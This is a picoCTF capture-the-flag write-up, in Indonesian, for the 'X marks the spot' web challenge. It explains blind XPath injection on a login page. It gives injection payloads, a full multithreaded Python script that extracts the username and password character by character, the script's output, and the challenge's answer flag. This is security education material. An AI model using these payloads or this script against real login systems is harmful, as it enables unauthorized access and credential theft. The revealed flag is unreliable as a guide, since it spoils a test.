---
title: picoCTF - X marks the spot
tags:
  - picoCTF
  - digital-forensics
---

# X marks the spot

> Platform/Event: picoCTF
> Category: Web Exploitation
> Difficulty: Hard

![{F266CB16-AD06-40B4-942A-C7197C2F13C6}](https://hackmd.io/_uploads/HJHeh-QHWl.png)

**Description**

Another login you have to bypass. Maybe you can find an injection that works?

## Technical Report

Pada saat kita membuka web nya, kita diberi sebuah login page dengan deskripsi yang sangat menarik,
![{93E6085D-A049-4BB1-8FA3-DA5349F6BEEE}](https://hackmd.io/_uploads/BJbC2-XSWx.png)

*This is my super secret website
Only I know the password, and I don't use any of those regular old unsafe query languages!*

Jika kita mengacu pada hint yang diberikan picoCTF, maka seharusnya kita diminta untuk melakukan XPATH Injection.

Hal ini juga dapat dikonfirmasi dengan hasil yang kita dapat pada saat kita memasukkan payload `' or true() or '`.

![image](https://hackmd.io/_uploads/H1I5zGXrWx.png)

Pada dasarnya, XPATH (XML Path Language) adalah query language (mirip seperti SQL) yang digunakan untuk mengakses/memilih elemen tertentu dalam dokumen XML.

Dikarenakan cara kerja yang mirip dengan SQL maka jika eksekusi query nya tidak dibuat dengan proper akan menimbulkan berbagai kerentanan, salah satunya adalah Blind XPATH Injection pada kasus/challenge ini.

Dikarenakan hasil yang kita dapat diatas pula, kita dapat mengkonfirmasi bahwa tipe serangan yang akan kita lakukan ini berupa Blind XPATH Injection.

Disini saya menggunakan berbagai sumber yang ada di Internet untuk mencari penyelesaian dari challenge ini, dan saya menemukan 1 sumber yang menjelaskan semuanya dengan sangat baik disini,
{%preview https://book.hacktricks.wiki/en/pentesting-web/xpath-injection.html %}
 
Setelahnya, kita akan mencoba menebak panjang dengan menggunakan payload, 
`' or string-length(//user[position0=<user_position>]/pass)=<pass_length> or ''='` 

Disini saya menebak nama field tempat menyimpan passwordnya adalah `pass` karena id pada form HTML nya bernama pass.
![image](https://hackmd.io/_uploads/H1mpNSmBZx.png)

Disini saya membuat script python yang mengautomasikan proses untuk brute forcing dan mendapatkan User serta Passwordnya.

```python=
import string
import requests
from tqdm import tqdm
from concurrent.futures import ThreadPoolExecutor, as_completed

url = "https://<url:port>"
alphabet = string.ascii_letters + "0123456789" + "{}_()"
MAX_THREADS = 10  # Adjust based on server limits

def find_char_at_position(xpath_expr, position):
    """Extract a single character at a given position"""
    for letter in alphabet:
        r = requests.post(
            url,
            data={
                "name": f"' or substring({xpath_expr},{position},1)='{letter}' or ''='",
                "pass": "",
            },
        )
        if "You&#39;re on the right path." in r.text:
            return position, letter
    return position, ""

def extract_field(xpath_expr, field_name):
    # Length determination
    length = 0
    for i in tqdm(range(64), desc=f"Determining {field_name} Length"):
        r = requests.post(
            url,
            data={
                "name": f"' or string-length({xpath_expr})={i} or ''='",
                "pass": "",
            },
        )
        if "You&#39;re on the right path." in r.text:
            length = i
            break

    print(f"{field_name} Length: {length}")

    # Multithreaded character extraction
    results = [""] * (length + 1)  # Store results by position
    
    with tqdm(total=length, desc=f"Finding {field_name}") as pbar:
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            # Submit all positions to be extracted in parallel
            futures = {executor.submit(find_char_at_position, xpath_expr, i): i 
                      for i in range(1, length + 1)}
            
            for future in as_completed(futures):
                position, letter = future.result()
                results[position] = letter
                pbar.update(1)
                # Build and show current progress
                current = "".join(results[1:position+1])
                if current:
                    pbar.write(f"Current {field_name}: {current}")
    
    found_value = "".join(results[1:])
    return found_value

# Extract Name
name = extract_field("//user[position()=3]/name", "Name")
print(f"Final Name: {name}")

# Extract Password/Flag
flag = extract_field("//user[position()=3]/pass", "Password/Flag")
print(f"Final Password/Flag: {flag}")
```

Disitu saya menggunakan user pada posisi 3 karena saya mencarinya manual sebelumnya, dan tidak menemukan apa apa pada user posisi 1.

Saat script dijalankan, program akan melakukan bruteforce dengan mencoba segala kemungkinan yang ada, dan ditebak karakter per karakter.
Saat script selesai dijalankan, script akan mengembalikan Flag dan juga nama User.

```shell=
PS E:\Hydraa\CTF\picoCTF\xMarks> & C:/Users/Hydraa/AppData/Local/Programs/Python/Python312/python.exe e:/Hydraa/CTF/picoCTF/xMarks/explo.py
Determining Name Length:   8%|███████████▉                                                                                                                                             | 5/64 [00:08<01:43,  1.76s/it]
Name Length: 5
Current Name: a
Current Name: ad
Current Name: adi
Current Name: adm
Current Name: admin
Finding Name: 100%|█████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 5/5 [00:10<00:00,  2.10s/it]
Final Name: admin
Determining Password/Flag Length:  78%|███████████████████████████████████████████████████████████████████████████████████████████████████████████████▋                               | 50/64 [00:44<00:12,  1.13it/s]
Password/Flag Length: 50
Current Password/Flag: c
Current Password/Flag: ch
Current Password/Flag: i
Current Password/Flag: ichf
.....
.....
.....                                                                       
Current Password/Flag: picoCTF{h0p3fully_u_t0ok_th3_r1ght_xp4th_                                                                                                                                                       
Current Password/Flag: picoCTF{h0p3fully_u_t0ok_th3_r1ght_xp4th_543cf5                                                                                                                                                 
Current Password/Flag: picoCTF{h0p3fully_u_t0ok_th3_r1ght_xp4th_543cf5ed}                                                                                                                                              
Finding Password/Flag: 100%|██████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 50/50 [02:30<00:00,  3.01s/it] 
Final Password/Flag: picoCTF{h0p3fully_u_t0ok_th3_r1ght_xp4th_543cf5ed}
```

### Flag: picoCTF{h0p3fully_u_t0ok_th3_r1ght_xp4th_543cf5ed}